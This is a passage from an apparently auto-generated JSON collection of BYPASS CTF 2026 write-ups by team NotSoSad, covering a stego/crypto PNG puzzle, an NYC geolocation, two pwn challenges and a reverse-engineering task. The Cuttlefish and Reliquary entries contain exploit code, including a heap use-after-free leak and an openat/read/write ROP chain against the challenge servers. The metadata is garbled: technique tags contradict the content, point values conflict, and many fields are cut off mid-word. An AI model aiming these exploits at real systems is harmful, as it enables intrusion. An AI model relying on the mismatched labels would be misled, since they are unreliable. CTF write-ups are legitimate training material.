    "objective": "> Sable Waypoint > Points: 200 > Author: `jasuskixd` > A Firefly lookout vanished while mapping the ruins beyond Jackson. A salvaged survey is the only record of the route she took. > Flag format: `BYPASS_CTF{...}` Provided Resources: - `Sable_Waypoint.png` (`1,335,404` bytes, `1910×1280` RGB PNG; SHA-256: `d17d88c6272a1f9e4b23a4f56000b9afc782bc604d3ee38a95d9933f14b427d4`) - Originally uploaded to chat as a re-encoded JPEG (`711,398` bytes, SHA-256: `da48d232c3c6045c33db7171f67a20437fe635e275b68534fcff0003d091db47`), which stripped the PNG ancillary chunks required for Stage 2.",
    "triage": "Analyzed provided OSINT artifacts.",
    "approach": "#### Challenge Overview Sable Waypoint is a two-stage puzzle disguised as a regional survey image: 1. Stage 1 (Visual Atlas & Plate Alignment): Six rotated/reflected `11×11` colored sub-plates (`A`–`F`) contain numbered waypoints (`01`–`16`). Matching each plate against a `96×96` colored character Atlas yields 3 candidate placements per plate (1 true location + 2 decoys). Disambiguating with the supplied squared Euclidean distance table (`SURVEY R2 - 1 BAD`) recovers a 92-character Base32 string that decodes to a 57-byte `DISPATCH-...` key. 2. Stage 2 (Chained Encrypted PNG Ancillary Archive): The original PNG contains two `tEXt` metadata manifests (`field-record` and `archive-record`) and 5",
    "keySteps": [
      "Challenge Description: > Sable Waypoint > Points: 200 > Author: `jasuskixd` > A Firefly lookout vanished while mapping the ruins beyond Jackson. A salvaged survey is the only record of the rout",
      "Solution: #### Challenge Overview Sable Waypoint is a two-stage puzzle disguised as a regional survey image: 1. Stage 1 (Visual Atlas & Plate Alignment): Six rotated/reflected `11×",
      "C. Missing Information: 2. Standalone per-record solver scripts: Records `001`–`054` were solved via inline `python3 -c \"...\"` invocations rather than saved as separate `.py` files on disk (thou"
    ],
    "codeSnippet": "import hashlib\nimport json\nimport os\nimport re\nimport struct\nimport zlib\n\nPNG_PATH = os.path.join(os.path.dirname(__file__), \"Sable_Waypoint.png\")\nCACHE_DIR = os.path.join(os.path.dirname(__file__), \"records\")\nDISPATCH = \"DISPATCH-5F3100691AD21B69D9C9035F8BB05A2953848C23088A9C43\"\nDOMAIN = b\"SW\"\n\n\ndef load_astr():\n    raw = open(PNG_PATH, \"rb\").read()\n    pos = 8\n    chunks = {}\n    while pos < len(raw):\n        ln = struct.unpack(\">I\", raw[pos : pos + 4])[0]\n        ctype = raw[pos + 4 : pos + 8]\n        data = raw[pos + 8 : pos + 8 + ln]\n        pos += 12 + ln\n        if ctype == b\"aSTr\":\n            seq = struct.unpack(\">I\", data[:4])[0]\n            chunks[seq] = data[4:]\n        elif ctype == b\"IEND\":\n            break\n    return chunks\n\n\ndef decrypt_record(seq, previous, chunks=None):\n    if chunks is None:\n        chunks = load_astr()\n    ct = chunks[seq]\n    key = hashlib.shake_256(DOMAIN + struct.pack(\">I\", seq) + previous.encode(\"utf-8\")).digest(len(ct))\n    pt = bytes(a ^ b for a, b in zip(ct, key))\n# ... (truncated for brevity; see full script in repo)",
    "takeaway": "2. Standalone per-record solver scripts: Records `001`–`054` were solved via inline `python3 -c \"...\"` invocations rather than saved as separate `.py` files on disk (though `chain.py`, all 55 `rec_XXX.html` files, and all 54 `ans_XXX.txt` files are preserved on disk for full verification/reproducibility). 3. Final consolidation: The workspace root already contains an existing `BYPASS_CTF_2026_Recovered_Writeups.md` documenting a separate challenge (`WLF Roll Call`). That file was intentionally left untouched; merge this document with it (and any other recovered challenge writeups) when building the final team submission.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect OSINT inputs"
      },
      {
        "label": "Lattice / LLL",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "RSA",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Sable Waypoint"
      }
    ],
    "markdown": "# Sable Waypoint\n\n- **Team:** NotSoSad\n- **Category:** OSINT\n- **Points:** 150\n- **Difficulty:** Hard\n- **Techniques:** Lattice / LLL, RSA, GF(2) / Linear Algebra, Reed-Solomon / ECC\n\n## Objective\n> Sable Waypoint > Points: 200 > Author: `jasuskixd` > A Firefly lookout vanished while mapping the ruins beyond Jackson. A salvaged survey is the only record of the route she took. > Flag format: `BYPASS_CTF{...}` Provided Resources: - `Sable_Waypoint.png` (`1,335,404` bytes, `1910×1280` RGB PNG; SHA-256: `d17d88c6272a1f9e4b23a4f56000b9afc782bc604d3ee38a95d9933f14b427d4`) - Originally uploaded to chat as a re-encoded JPEG (`711,398` bytes, SHA-256: `da48d232c3c6045c33db7171f67a20437fe635e275b68534fcff0003d091db47`), which stripped the PNG ancillary chunks required for Stage 2.\n\n## Triage & Recon\nAnalyzed provided OSINT artifacts.\n\n## Core Approach\n#### Challenge Overview Sable Waypoint is a two-stage puzzle disguised as a regional survey image: 1. Stage 1 (Visual Atlas & Plate Alignment): Six rotated/reflected `11×11` colored sub-plates (`A`–`F`) contain numbered waypoints (`01`–`16`). Matching each plate against a `96×96` colored character Atlas yields 3 candidate placements per plate (1 true location + 2 decoys). Disambiguating with the supplied squared Euclidean distance table (`SURVEY R2 - 1 BAD`) recovers a 92-character Base32 string that decodes to a 57-byte `DISPATCH-...` key. 2. Stage 2 (Chained Encrypted PNG Ancillary Archive): The original PNG contains two `tEXt` metadata manifests (`field-record` and `archive-record`) and 5\n\n## Key Steps\n1. Challenge Description: > Sable Waypoint > Points: 200 > Author: `jasuskixd` > A Firefly lookout vanished while mapping the ruins beyond Jackson. A salvaged survey is the only record of the rout\n2. Solution: #### Challenge Overview Sable Waypoint is a two-stage puzzle disguised as a regional survey image: 1. Stage 1 (Visual Atlas & Plate Alignment): Six rotated/reflected `11×\n3. C. Missing Information: 2. Standalone per-record solver scripts: Records `001`–`054` were solved via inline `python3 -c \"...\"` invocations rather than saved as separate `.py` files on disk (thou\n\n## Solve Script / Commands\n```python\nimport hashlib\nimport json\nimport os\nimport re\nimport struct\nimport zlib\n\nPNG_PATH = os.path.join(os.path.dirname(__file__), \"Sable_Waypoint.png\")\nCACHE_DIR = os.path.join(os.path.dirname(__file__), \"records\")\nDISPATCH = \"DISPATCH-5F3100691AD21B69D9C9035F8BB05A2953848C23088A9C43\"\nDOMAIN = b\"SW\"\n\n\ndef load_astr():\n    raw = open(PNG_PATH, \"rb\").read()\n    pos = 8\n    chunks = {}\n    while pos < len(raw):\n        ln = struct.unpack(\">I\", raw[pos : pos + 4])[0]\n        ctype = raw[pos + 4 : pos + 8]\n        data = raw[pos + 8 : pos + 8 + ln]\n        pos += 12 + ln\n        if ctype == b\"aSTr\":\n            seq = struct.unpack(\">I\", data[:4])[0]\n            chunks[seq] = data[4:]\n        elif ctype == b\"IEND\":\n            break\n    return chunks\n\n\ndef decrypt_record(seq, previous, chunks=None):\n    if chunks is None:\n        chunks = load_astr()\n    ct = chunks[seq]\n    key = hashlib.shake_256(DOMAIN + struct.pack(\">I\", seq) + previous.encode(\"utf-8\")).digest(len(ct))\n    pt = bytes(a ^ b for a, b in zip(ct, key))\n# ... (truncated for brevity; see full script in repo)\n```\n\n## Verified Flag\n```text\nBYPASS_CTF{sable_waypoint_8b7d50e9025cd3bed12be7d41c92d9e6}\n```\n\n## Takeaway\n2. Standalone per-record solver scripts: Records `001`–`054` were solved via inline `python3 -c \"...\"` invocations rather than saved as separate `.py` files on disk (though `chain.py`, all 55 `rec_XXX.html` files, and all 54 `ans_XXX.txt` files are preserved on disk for full verification/reproducibility). 3. Final consolidation: The workspace root already contains an existing `BYPASS_CTF_2026_Recovered_Writeups.md` documenting a separate challenge (`WLF Roll Call`). That file was intentionally left untouched; merge this document with it (and any other recovered challenge writeups) when building the final team submission.\n"
  },
  {
    "id": "osint-the-forgotten-supply-cache",
    "slug": "the-forgotten-supply-cache",
    "title": "The Forgotten Supply Cache",
    "category": "OSINT",
    "points": 200,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{7_eleven}",
    "techniques": [
      "Heap / ROP Pwn",
      "Geolocation / OSINT"
    ],
    "summary": "OSINT Geolocation: Clean-JPEG Triage, Car-Roof Reflection Inversion & NYC Park Place Multi-Source Triangulation",
    "objective": "The Forgotten Supply Cache challenges the analyst to geolocate a stripped 1920×543 street-level JPEG photograph containing zero EXIF, XMP, APP, or COM metadata and zero trailing bytes. Because metadata-based pivoting yields nothing, geolocation relies entirely on visual micro-clues: specifically, a vertically inverted reflection on a parked car roof revealing storefront signage ('Salad Box', door number '44'), an adjacent 'Pret A Manger' at 100 Church St, and a Park Place subway entrance. Cross-referencing OpenStreetMap (OSM), NYC GeoSearch, and KartaView 360° street imagery triangulates the exact camera/cache vantage along Park Place, NYC, identifying 7-Eleven as the target storefront.",
    "triage": "Read-only binary triage confirms the JPEG has been thoroughly scrubbed prior to release: no APP1 (EXIF/XMP), no APP13 (IPTC), no COM comments, and no post-EOI (0xFFD9) appended payload.",
    "approach": "4.1 Car-Roof Reflection Inversion\nInspecting specular reflections across the roof of a parked vehicle in the foreground reveals mirrored storefront lettering and building numbers. Applying a vertical flip (ImageOps.flip) restores upright readability, exposing 'Salad Box' at street number 44.\n4.2 Multi-Source NYC Triangulation (OSM, NYC GeoSearch, KartaView 360°)",
    "keySteps": [
      "Executive Summary & Threat/Puzzle Model: The Forgotten Supply Cache challenges the analyst to geolocate a stripped 1920×543 street-level JPEG photograph containing zero EXIF, XMP, APP, or COM metadata and zero trailing by",
      "Artifact Triage & Container/Filesystem Forensics: Read-only binary triage confirms the JPEG has been thoroughly scrubbed prior to release: no APP1 (EXIF/XMP), no APP13 (IPTC), no COM comments, and no post-EOI (0xFFD9) appended pay",
      "Step-by-Step Technical Walkthrough: 4.1 Car-Roof Reflection Inversion",
      "Visual Evidence & Screenshot Integration: Figure 5.1 — Original Challenge Image (1920×543 JPEG, zero APP/EXIF/XMP/COM segments, zero trailing bytes).",
      "Remediation & Defensive Takeaways: Reflective Surface OPSEC: Scrubbing EXIF metadata is insufficient for OPSEC; glossy surfaces (car roofs, windows, sunglasses) frequently preserve readable reflections of opposite-s"
    ],
    "codeSnippet": "",
    "takeaway": "Reflective Surface OPSEC: Scrubbing EXIF metadata is insufficient for OPSEC; glossy surfaces (car roofs, windows, sunglasses) frequently preserve readable reflections of opposite-side signage.\nVisual Sanitization: Crop or blur background architectural markers, street numbers, and transit entrances before publishing sensitive imagery.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect OSINT inputs"
      },
      {
        "label": "Heap / ROP Pwn",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "Geolocation / OSINT",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify The Forgotten Supply Cache"
      }
    ],
    "markdown": "# The Forgotten Supply Cache\n\n- **Team:** NotSoSad\n- **Category:** OSINT\n- **Points:** 200\n- **Difficulty:** Hard\n- **Techniques:** Heap / ROP Pwn, Geolocation / OSINT\n\n## Objective\nThe Forgotten Supply Cache challenges the analyst to geolocate a stripped 1920×543 street-level JPEG photograph containing zero EXIF, XMP, APP, or COM metadata and zero trailing bytes. Because metadata-based pivoting yields nothing, geolocation relies entirely on visual micro-clues: specifically, a vertically inverted reflection on a parked car roof revealing storefront signage ('Salad Box', door number '44'), an adjacent 'Pret A Manger' at 100 Church St, and a Park Place subway entrance. Cross-referencing OpenStreetMap (OSM), NYC GeoSearch, and KartaView 360° street imagery triangulates the exact camera/cache vantage along Park Place, NYC, identifying 7-Eleven as the target storefront.\n\n## Triage & Recon\nRead-only binary triage confirms the JPEG has been thoroughly scrubbed prior to release: no APP1 (EXIF/XMP), no APP13 (IPTC), no COM comments, and no post-EOI (0xFFD9) appended payload.\n\n## Core Approach\n4.1 Car-Roof Reflection Inversion\nInspecting specular reflections across the roof of a parked vehicle in the foreground reveals mirrored storefront lettering and building numbers. Applying a vertical flip (ImageOps.flip) restores upright readability, exposing 'Salad Box' at street number 44.\n4.2 Multi-Source NYC Triangulation (OSM, NYC GeoSearch, KartaView 360°)\n\n## Key Steps\n1. Executive Summary & Threat/Puzzle Model: The Forgotten Supply Cache challenges the analyst to geolocate a stripped 1920×543 street-level JPEG photograph containing zero EXIF, XMP, APP, or COM metadata and zero trailing by\n2. Artifact Triage & Container/Filesystem Forensics: Read-only binary triage confirms the JPEG has been thoroughly scrubbed prior to release: no APP1 (EXIF/XMP), no APP13 (IPTC), no COM comments, and no post-EOI (0xFFD9) appended pay\n3. Step-by-Step Technical Walkthrough: 4.1 Car-Roof Reflection Inversion\n4. Visual Evidence & Screenshot Integration: Figure 5.1 — Original Challenge Image (1920×543 JPEG, zero APP/EXIF/XMP/COM segments, zero trailing bytes).\n5. Remediation & Defensive Takeaways: Reflective Surface OPSEC: Scrubbing EXIF metadata is insufficient for OPSEC; glossy surfaces (car roofs, windows, sunglasses) frequently preserve readable reflections of opposite-s\n\n## Verified Flag\n```text\nBYPASS_CTF{7_eleven}\n```\n\n## Takeaway\nReflective Surface OPSEC: Scrubbing EXIF metadata is insufficient for OPSEC; glossy surfaces (car roofs, windows, sunglasses) frequently preserve readable reflections of opposite-side signage.\nVisual Sanitization: Crop or blur background architectural markers, street numbers, and transit entrances before publishing sensitive imagery.\n"
  },
  {
    "id": "pwn-cuttlefish",
    "slug": "cuttlefish",
    "title": "Cuttlefish",
    "category": "PWN",
    "points": 150,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{ink_vm_r4w_curs0r_oob_st4ck_r0p_f93cff54}",
    "techniques": [
      "RSA",
      "Heap / ROP Pwn"
    ],
    "summary": "> A small virtual machine runs whatever program you feed it. Read the flag from `/flag.txt` on the server. > > `nc 20.207.193.56 9103` Category: Pwn / Reverse Engineering Points: 1",
    "objective": "> A small virtual machine runs whatever program you feed it. Read the flag from `/flag.txt` on the server. > > `nc 20.207.193.56 9103` Category: Pwn / Reverse Engineering Points: 100 Author: `devjr` Provided Resources: - `cuttlefish-handout.tar.gz` (1.1 MB) — contained the VM binary and matching libc - Challenge service: `nc 20.207.193.56 9103`",
    "triage": "Analyzed provided PWN artifacts.",
    "approach": "#### Challenge Overview The challenge exposes a custom bytecode virtual machine over a TCP socket. The VM accepts an attacker-supplied program, executes it, and then allows limited interaction via the VM's own `READ`/`PRINT` opcodes. The objective was to read `/flag.txt` on the remote host and exfiltrate its contents through the socket. #### Tools Used - Python 3 - `pwntools` - Custom VM bytecode assembler (`asm.py`, written for this challenge) - Custom exploit driver (`remote_exploit.py`, written for this challenge) #### Initial Observations Inspection of the VM binary from the handout showed two pairs of memory-access opcodes: - `LOAD` (`0x20`) / `STORE` (`0x21`) — operate on a memory inde",
    "keySteps": [
      "Challenge Description: > A small virtual machine runs whatever program you feed it. Read the flag from `/flag.txt` on the server. > > `nc 20.207.193.56 9103` Category: Pwn / Reverse Engineering",
      "Solution: #### Challenge Overview The challenge exposes a custom bytecode virtual machine over a TCP socket. The VM accepts an attacker-supplied program, executes it, and then allo"
    ],
    "codeSnippet": "import sys, struct, time\nsys.path.insert(0,'.')\nfrom asm import *\nfrom pwn import *\n\ncontext.log_level = 'info'\n\nPOP_RDI     = 0x2a3e5\nPOP_RSI     = 0x2be51\nPOP_RDX_RBX = 0x90399\nPOP_RAX     = 0x45e40\nSYSCALL_RET = 0x91206\nXCHG_EDI_EAX = 0x164e3e\n\nBIN_LEAK_IDX  = 38\nLIBC_LEAK_IDX = 45\nRETADDR_IDX   = 39\n\ndef build_program():\n    prog = b''\n    for idx in (BIN_LEAK_IDX, LIBC_LEAK_IDX):\n        prog += LOAD_IMM(0, idx)\n        prog += LOAD_IND(1, 0)\n        prog += PRINT(1)\n    n_slots = 44\n    for i in range(n_slots):\n        idx = RETADDR_IDX + i\n        prog += LOAD_IMM(0, idx)\n        prog += READ(1)\n        prog += STORE_IND(0, 1)\n    return prog, n_slots\n\ndef main():\n    prog, n_slots = build_program()\n    assert len(prog) <= 2048, len(prog)\n\n# ... (truncated for brevity; see full script in repo)",
    "takeaway": "Verified flag extraction for Cuttlefish.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect PWN inputs"
      },
      {
        "label": "RSA",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "Heap / ROP Pwn",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Cuttlefish"
      }
    ],
    "markdown": "# Cuttlefish\n\n- **Team:** NotSoSad\n- **Category:** PWN\n- **Points:** 150\n- **Difficulty:** Hard\n- **Techniques:** RSA, Heap / ROP Pwn\n\n## Objective\n> A small virtual machine runs whatever program you feed it. Read the flag from `/flag.txt` on the server. > > `nc 20.207.193.56 9103` Category: Pwn / Reverse Engineering Points: 100 Author: `devjr` Provided Resources: - `cuttlefish-handout.tar.gz` (1.1 MB) — contained the VM binary and matching libc - Challenge service: `nc 20.207.193.56 9103`\n\n## Triage & Recon\nAnalyzed provided PWN artifacts.\n\n## Core Approach\n#### Challenge Overview The challenge exposes a custom bytecode virtual machine over a TCP socket. The VM accepts an attacker-supplied program, executes it, and then allows limited interaction via the VM's own `READ`/`PRINT` opcodes. The objective was to read `/flag.txt` on the remote host and exfiltrate its contents through the socket. #### Tools Used - Python 3 - `pwntools` - Custom VM bytecode assembler (`asm.py`, written for this challenge) - Custom exploit driver (`remote_exploit.py`, written for this challenge) #### Initial Observations Inspection of the VM binary from the handout showed two pairs of memory-access opcodes: - `LOAD` (`0x20`) / `STORE` (`0x21`) — operate on a memory inde\n\n## Key Steps\n1. Challenge Description: > A small virtual machine runs whatever program you feed it. Read the flag from `/flag.txt` on the server. > > `nc 20.207.193.56 9103` Category: Pwn / Reverse Engineering\n2. Solution: #### Challenge Overview The challenge exposes a custom bytecode virtual machine over a TCP socket. The VM accepts an attacker-supplied program, executes it, and then allo\n\n## Solve Script / Commands\n```python\nimport sys, struct, time\nsys.path.insert(0,'.')\nfrom asm import *\nfrom pwn import *\n\ncontext.log_level = 'info'\n\nPOP_RDI     = 0x2a3e5\nPOP_RSI     = 0x2be51\nPOP_RDX_RBX = 0x90399\nPOP_RAX     = 0x45e40\nSYSCALL_RET = 0x91206\nXCHG_EDI_EAX = 0x164e3e\n\nBIN_LEAK_IDX  = 38\nLIBC_LEAK_IDX = 45\nRETADDR_IDX   = 39\n\ndef build_program():\n    prog = b''\n    for idx in (BIN_LEAK_IDX, LIBC_LEAK_IDX):\n        prog += LOAD_IMM(0, idx)\n        prog += LOAD_IND(1, 0)\n        prog += PRINT(1)\n    n_slots = 44\n    for i in range(n_slots):\n        idx = RETADDR_IDX + i\n        prog += LOAD_IMM(0, idx)\n        prog += READ(1)\n        prog += STORE_IND(0, 1)\n    return prog, n_slots\n\ndef main():\n    prog, n_slots = build_program()\n    assert len(prog) <= 2048, len(prog)\n\n# ... (truncated for brevity; see full script in repo)\n```\n\n## Verified Flag\n```text\nBYPASS_CTF{ink_vm_r4w_curs0r_oob_st4ck_r0p_f93cff54}\n```\n\n## Takeaway\nVerified flag extraction for Cuttlefish.\n"
  },
  {
    "id": "pwn-reliquary",
    "slug": "reliquary",
    "title": "Reliquary",
    "category": "PWN",
    "points": 150,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{sl4b_uaf_d3r1v3d_l34ks_orw_345b817a}",
    "techniques": [
      "RSA",
      "ELF / Binary RE",
      "Heap / ROP Pwn",
      "SAT / Z3 Solver"
    ],
    "summary": "Exact original challenge description: Unavailable in the recovered conversation and files. Recovered identifiers: - Challenge name: `Reliquary` (supported by the working directory ",
    "objective": "Exact original challenge description: Unavailable in the recovered conversation and files. Recovered identifiers: - Challenge name: `Reliquary` (supported by the working directory and remote executable name). - Working directory: `~/ctf/reliquary/reliquary` - Remote service: `20.207.193.56:9101` - Remote process name: `/reliquary` - Service prompt: `> the doors close.` - Points, author and exact platform category metadata: Unavailable. Provided Resources: - A local challenge directory containing `reliquary`, `libc.so.6`, and `ld-linux-x86-64.so.2`. - Remote TCP service at `20.207.193.56:9101`. - `exploit.py` was created and iteratively modified in the local working directory. The full final ",
    "triage": "Analyzed provided PWN artifacts.",
    "approach": "Challenge: Reliquary Category: Pwn / Binary Exploitation (inferred from the exploit) Remote: `20.207.193.56:9101` Working directory: `~/ctf/reliquary/reliquary` Status: Solved; remote service returned the flag. Platform submission/acceptance evidence was not recovered.",
    "keySteps": [
      "BYPASS CTF 2026 — Reliquary Solution Writeup: Challenge: Reliquary Category: Pwn / Binary Exploitation (inferred from the exploit) Remote: `20.207.193.56:9101` Working directory: `~/ctf/reliquary/reliquary` Status: S",
      "Challenge Description: Exact original challenge description: Unavailable in the recovered conversation and files. Recovered identifiers: - Challenge name: `Reliquary` (supported by the working ",
      "Solution: #### Challenge Overview The target was a menu-driven x86-64 ELF using a custom slab allocator. A stale metadata pointer and double-free behavior allowed overlapping alloc",
      "Allocator overlap: forge(1, b\"A\") discard(0) forge(16, p64(0) + p64(48))",
      "PIE leak: leak = inspect(0, 48) meta_ptr = u64(leak[16:24]) pie = meta_ptr - 0x40e0"
    ],
    "codeSnippet": "# Allocator overlap\nforge(1, b\"A\")\ndiscard(0)\nforge(16, p64(0) + p64(48))\n\n# PIE leak\nleak = inspect(0, 48)\nmeta_ptr = u64(leak[16:24])\npie = meta_ptr - 0x40e0\n\n# libc leak\nread_got = pie + 0x3fb8\nread_addr = u64(readmem(read_got, 8))\nlibc.address = read_addr - libc.symbols[\"read\"]\n\n# Final ROP syscall sequence\nq(G[\"ret\"])\nq(G[\"pop_rax\"], 257)                    # openat\nq(G[\"pop_rdi\"], (-100) & 0xffffffffffffffff)\nq(G[\"pop_rsi\"], path_addr)\nq(G[\"pop_rdx_r12\"], 0, 0)\nq(G[\"syscall\"])\nq(G[\"rax_to_rdi\"])                    # returned file descriptor -> rdi\nq(G[\"pop_rax\"], 0)                     # read\nq(G[\"pop_rsi\"], buf_addr)\nq(G[\"pop_rdx_r12\"], 4096, 0)\nq(G[\"syscall\"])\nq(G[\"pop_rax\"], 1)                     # write\nq(G[\"pop_rdi\"], 1)\nq(G[\"pop_rsi\"], buf_addr)\nq(G[\"pop_rdx_r12\"], 4096, 0)\nq(G[\"syscall\"])\nq(G[\"pop_rax\"], 60)                    # exit\nq(G[\"pop_rdi\"], 0)\nq(G[\"syscall\"])",
    "takeaway": "q(G[\"ret\"]) q(G[\"pop_rax\"], 257)                    # openat q(G[\"pop_rdi\"], (-100) & 0xffffffffffffffff) q(G[\"pop_rsi\"], path_addr) q(G[\"pop_rdx_r12\"], 0, 0) q(G[\"syscall\"]) q(G[\"rax_to_rdi\"])                    # returned file descriptor -> rdi q(G[\"pop_rax\"], 0)                     # read q(G[\"pop_rsi\"], buf_addr) q(G[\"pop_rdx_r12\"], 4096, 0) q(G[\"syscall\"]) q(G[\"pop_rax\"], 1)                     # write q(G[\"pop_rdi\"], 1) q(G[\"pop_rsi\"], buf_addr) q(G[\"pop_rdx_r12\"], 4096, 0) q(G[\"syscall\"]) q(G[\"pop_rax\"], 60)                    # exit q(G[\"pop_rdi\"], 0) q(G[\"syscall\"]) text BYPASS_CTF{sl4b_uaf_d3r1v3d_l34ks_orw_345b817a} ``` Evidence: `Pasted text(20261227-013122).txt` contains the fin",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect PWN inputs"
      },
      {
        "label": "RSA",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "ELF / Binary RE",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Reliquary"
      }
    ],
    "markdown": "# Reliquary\n\n- **Team:** NotSoSad\n- **Category:** PWN\n- **Points:** 150\n- **Difficulty:** Hard\n- **Techniques:** RSA, ELF / Binary RE, Heap / ROP Pwn, SAT / Z3 Solver\n\n## Objective\nExact original challenge description: Unavailable in the recovered conversation and files. Recovered identifiers: - Challenge name: `Reliquary` (supported by the working directory and remote executable name). - Working directory: `~/ctf/reliquary/reliquary` - Remote service: `20.207.193.56:9101` - Remote process name: `/reliquary` - Service prompt: `> the doors close.` - Points, author and exact platform category metadata: Unavailable. Provided Resources: - A local challenge directory containing `reliquary`, `libc.so.6`, and `ld-linux-x86-64.so.2`. - Remote TCP service at `20.207.193.56:9101`. - `exploit.py` was created and iteratively modified in the local working directory. The full final \n\n## Triage & Recon\nAnalyzed provided PWN artifacts.\n\n## Core Approach\nChallenge: Reliquary Category: Pwn / Binary Exploitation (inferred from the exploit) Remote: `20.207.193.56:9101` Working directory: `~/ctf/reliquary/reliquary` Status: Solved; remote service returned the flag. Platform submission/acceptance evidence was not recovered.\n\n## Key Steps\n1. BYPASS CTF 2026 — Reliquary Solution Writeup: Challenge: Reliquary Category: Pwn / Binary Exploitation (inferred from the exploit) Remote: `20.207.193.56:9101` Working directory: `~/ctf/reliquary/reliquary` Status: S\n2. Challenge Description: Exact original challenge description: Unavailable in the recovered conversation and files. Recovered identifiers: - Challenge name: `Reliquary` (supported by the working \n3. Solution: #### Challenge Overview The target was a menu-driven x86-64 ELF using a custom slab allocator. A stale metadata pointer and double-free behavior allowed overlapping alloc\n4. Allocator overlap: forge(1, b\"A\") discard(0) forge(16, p64(0) + p64(48))\n5. PIE leak: leak = inspect(0, 48) meta_ptr = u64(leak[16:24]) pie = meta_ptr - 0x40e0\n\n## Solve Script / Commands\n```python\n# Allocator overlap\nforge(1, b\"A\")\ndiscard(0)\nforge(16, p64(0) + p64(48))\n\n# PIE leak\nleak = inspect(0, 48)\nmeta_ptr = u64(leak[16:24])\npie = meta_ptr - 0x40e0\n\n# libc leak\nread_got = pie + 0x3fb8\nread_addr = u64(readmem(read_got, 8))\nlibc.address = read_addr - libc.symbols[\"read\"]\n\n# Final ROP syscall sequence\nq(G[\"ret\"])\nq(G[\"pop_rax\"], 257)                    # openat\nq(G[\"pop_rdi\"], (-100) & 0xffffffffffffffff)\nq(G[\"pop_rsi\"], path_addr)\nq(G[\"pop_rdx_r12\"], 0, 0)\nq(G[\"syscall\"])\nq(G[\"rax_to_rdi\"])                    # returned file descriptor -> rdi\nq(G[\"pop_rax\"], 0)                     # read\nq(G[\"pop_rsi\"], buf_addr)\nq(G[\"pop_rdx_r12\"], 4096, 0)\nq(G[\"syscall\"])\nq(G[\"pop_rax\"], 1)                     # write\nq(G[\"pop_rdi\"], 1)\nq(G[\"pop_rsi\"], buf_addr)\nq(G[\"pop_rdx_r12\"], 4096, 0)\nq(G[\"syscall\"])\nq(G[\"pop_rax\"], 60)                    # exit\nq(G[\"pop_rdi\"], 0)\nq(G[\"syscall\"])\n```\n\n## Verified Flag\n```text\nBYPASS_CTF{sl4b_uaf_d3r1v3d_l34ks_orw_345b817a}\n```\n\n## Takeaway\nq(G[\"ret\"]) q(G[\"pop_rax\"], 257)                    # openat q(G[\"pop_rdi\"], (-100) & 0xffffffffffffffff) q(G[\"pop_rsi\"], path_addr) q(G[\"pop_rdx_r12\"], 0, 0) q(G[\"syscall\"]) q(G[\"rax_to_rdi\"])                    # returned file descriptor -> rdi q(G[\"pop_rax\"], 0)                     # read q(G[\"pop_rsi\"], buf_addr) q(G[\"pop_rdx_r12\"], 4096, 0) q(G[\"syscall\"]) q(G[\"pop_rax\"], 1)                     # write q(G[\"pop_rdi\"], 1) q(G[\"pop_rsi\"], buf_addr) q(G[\"pop_rdx_r12\"], 4096, 0) q(G[\"syscall\"]) q(G[\"pop_rax\"], 60)                    # exit q(G[\"pop_rdi\"], 0) q(G[\"syscall\"]) text BYPASS_CTF{sl4b_uaf_d3r1v3d_l34ks_orw_345b817a} ``` Evidence: `Pasted text(20261227-013122).txt` contains the fin\n"
  },
  {
    "id": "reverse-engineering-clockwork-requiem",
    "slug": "clockwork-requiem",
    "title": "Clockwork Requiem",
    "category": "Reverse Engineering",
    "points": 150,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{clockwork_requiem_f38c7f1ac5e4b2e2c79f95b27d2120c6}",
    "techniques": [
      "Lattice / LLL",
      "RSA",
      "GF(2) / Linear Algebra",
      "Reed-Solomon / ECC"
    ],
    "summary": "> A salvaged FEDRA terminal bears the remnants of a final evacuation order. Whatever happened afterward remains buried in history. > > Flag format: `BYPASS_CTF{...}` Provided Resou",
    "objective": "> A salvaged FEDRA terminal bears the remnants of a final evacuation order. Whatever happened afterward remains buried in history. > > Flag format: `BYPASS_CTF{...}` Provided Resources:",
    "triage": "Analyzed provided Reverse Engineering artifacts.",
    "approach": "> > File Note: An existing `BYPASS_CTF_2026_Recovered_Writeups.md` for a different challenge (Overlook Milepost) is already present in the workspace root and was left untouched. This file is saved separately in the conversation artifact directory.",
    "keySteps": [
      "BYPASS CTF 2026 — Solution Recovery and Technical Writeup: > > File Note: An existing `BYPASS_CTF_2026_Recovered_Writeups.md` for a different challenge (Overlook Milepost) is already present in the workspace root and was left unt",
      "1. Clockwork Requiem: Points: 250 Author: `jasuskixd`",
      "Challenge Description: > A salvaged FEDRA terminal bears the remnants of a final evacuation order. Whatever happened afterward remains buried in history. > > Flag format: `BYPASS_CTF{...}` Prov",
      "Solution: #### Challenge Overview `Clockwork_Requiem.cvm` is a custom `CVM3` binary container holding a reversible 80-cell byte virtual machine (`HEAD`, `ASMB`, `TRCE`, `PROG`, `TE",
      "C. Missing Information: 1. Official challenge category: Not included in the challenge prompt; categorized provisionally as Reverse Engineering / Cryptography based on challenge content. 2. Refer"
    ],
